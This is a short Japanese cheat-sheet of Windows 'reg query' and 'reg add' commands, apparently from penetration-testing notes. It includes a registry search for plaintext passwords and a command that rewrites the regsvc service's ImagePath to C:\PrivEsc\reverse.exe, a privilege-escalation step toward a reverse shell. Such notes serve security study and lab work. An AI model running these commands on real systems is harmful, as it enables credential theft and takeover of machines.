# 文字列を使用してレジストリーを調べる（HKLM）

## Message

``reg query`` を使用して ``HKLM`` 配下を文字列検索する。  

- ``/f`` : 検索文字列（Filter）  
- ``/t`` : データ型指定（例：``REG_SZ``）  
- ``/s`` : サブキーを再帰的に検索  

出力が多い場合は ``findstr`` と組み合わせてさらに絞り込む。  
設定ミスや平文パスワードなどの痕跡調査に使用する。

## Command

```ps1 batch
reg query hklm /f password /t reg_sz /s | findstr "admin"
```

## Result

```ps1 stdout

```

## Tag

{none}

# キーを指定して上書／新規作成

## Message

``reg add`` を使用してレジストリ値を追加または上書きする。  

- ``/v`` : ValueName  
- ``/t`` : Type（例：``REG_EXPAND_SZ``）  
- ``/d`` : Data  
- ``/f`` : 確認なしで強制実行  

サービスの ``ImagePath`` 変更など、設定書き換え時に使用する。

## Command

```ps1 batch
reg add HKLM\SYSTEM\CurrentControlSet\services\regsvc /v ImagePath /t REG_EXPAND_SZ /d C:\PrivEsc\reverse.exe /f
```

## Result

```ps1 stdout

```

## Tag

{none}

# キーを指定してレジストリの設定を見る

## Message

``reg query`` で特定キーの現在設定を確認する。  
サービス設定や永続化設定の確認に使用する。

## Command

```ps1 batch
reg query HKLM\system\currentcontrolset\services\regsvc
```

## Result

```ps1 stdout

```

## Tag

{none}
